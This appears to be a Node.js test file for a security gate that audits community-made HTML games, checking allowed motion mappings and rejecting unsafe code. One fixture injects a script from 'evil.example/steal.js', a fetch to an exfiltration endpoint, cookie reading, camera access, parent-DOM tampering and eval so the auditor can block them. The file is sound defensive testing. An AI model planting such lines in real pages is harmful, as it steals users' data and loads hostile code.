import { test } from 'node:test';
import assert from 'node:assert/strict';
import { auditGameHtml, auditRepository, loadCanonicalEvents } from '../scripts/verify-community-game.mjs';

test('all shipped games and _template.html pass automated compatibility and security checks', () => {
    const report = auditRepository();
    assert.equal(report.ok, true, JSON.stringify(report.results.filter((r) => !r.ok), null, 2));
    assert.ok(report.results.length >= 10);
});

test('strict security gate accepts clean community game and blocks exfiltration, bad motions, and rogue scripts', () => {
    const events = loadCanonicalEvents();
    const clean = `<!DOCTYPE html><html><head>
        <script>
            window.MOTION_MAP = {
                jump: { type: 'tap', code: 'Space', keyCode: 32, key: ' ' },
                squat: { type: 'hold', code: 'ArrowDown', keyCode: 40, state: 'isSquatting' }
            };
        </script>
        <script src="../js/motion-bridge.js"></script>
    </head><body><canvas id="c"></canvas></body></html>`;
    const ok = auditGameHtml(clean, { canonicalEvents: events, strictSecurity: true });
    assert.equal(ok.ok, true, JSON.stringify(ok.errors));

    // Reject unknown motion name
    const badMove = clean.replace('jump:', 'backflip:');
    const rMove = auditGameHtml(badMove, { canonicalEvents: events, strictSecurity: true });
    assert.equal(rMove.ok, false);
    assert.ok(rMove.errors.some((e) => e.includes('backflip')));

    // Reject fetch exfiltration, getUserMedia, document.cookie, parent DOM, eval, and unknown external script
    const evil = clean.replace('</body>', `
        <script src="https://evil.example/steal.js"></script>
        <script>
            fetch('https://evil.example/exfil');
            navigator.mediaDevices.getUserMedia({ video: true });
            const c = document.cookie;
            window.parent.document.title = 'pwn';
            eval('1+1');
        </script></body>`);
    const rEvil = auditGameHtml(evil, { canonicalEvents: events, strictSecurity: true });
    assert.equal(rEvil.ok, false);
    assert.ok(rEvil.errors.some((e) => e.includes('no-fetch')));
    assert.ok(rEvil.errors.some((e) => e.includes('no-media')));
    assert.ok(rEvil.errors.some((e) => e.includes('no-cookie')));
    assert.ok(rEvil.errors.some((e) => e.includes('no-parent-dom')));
    assert.ok(rEvil.errors.some((e) => e.includes('no-eval')));
    assert.ok(rEvil.errors.some((e) => e.includes('script-allowlist')));
});
